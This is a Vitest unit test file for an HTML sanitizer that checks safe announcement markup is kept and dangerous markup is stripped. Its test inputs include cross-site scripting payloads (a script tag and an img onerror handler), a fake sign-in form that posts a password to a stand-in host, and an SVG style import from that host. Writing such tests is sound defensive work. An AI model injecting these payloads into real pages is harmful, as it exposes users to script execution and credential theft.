// @vitest-environment jsdom

import { describe, expect, it } from 'vitest';
import { sanitizeHtml } from '../sanitize-html';

describe('sanitizeHtml', () => {
    it('preserves safe announcement markup', () => {
        expect(sanitizeHtml('<strong>Notice</strong>')).toBe('<strong>Notice</strong>');
    });

    it('removes executable markup and unsafe attributes', () => {
        const sanitized = sanitizeHtml(
            '<script>alert(1)</script><img src="x" onerror="alert(1)">'
        );

        expect(sanitized).not.toContain('<script');
        expect(sanitized).not.toContain('onerror');
        expect(sanitized).toContain('<img src="x">');
    });

    it('removes phishing form controls and SVG style elements', () => {
        const sanitized = sanitizeHtml(
            '<form action="https://tracker.example/collect"><input type="password" name="pw">' +
            '<button>Sign in</button></form>' +
            '<svg><style>@import "https://tracker.example/x.css";</style></svg>'
        );
        expect(sanitized).not.toContain('<form');
        expect(sanitized).not.toContain('<input');
        expect(sanitized).not.toContain('<button');
        expect(sanitized).not.toContain('@import');
    });

    it('returns an empty string for non-string values', () => {
        expect(sanitizeHtml(null)).toBe('');
        expect(sanitizeHtml({ value: '<strong>unsafe ref</strong>' })).toBe('');
    });
});
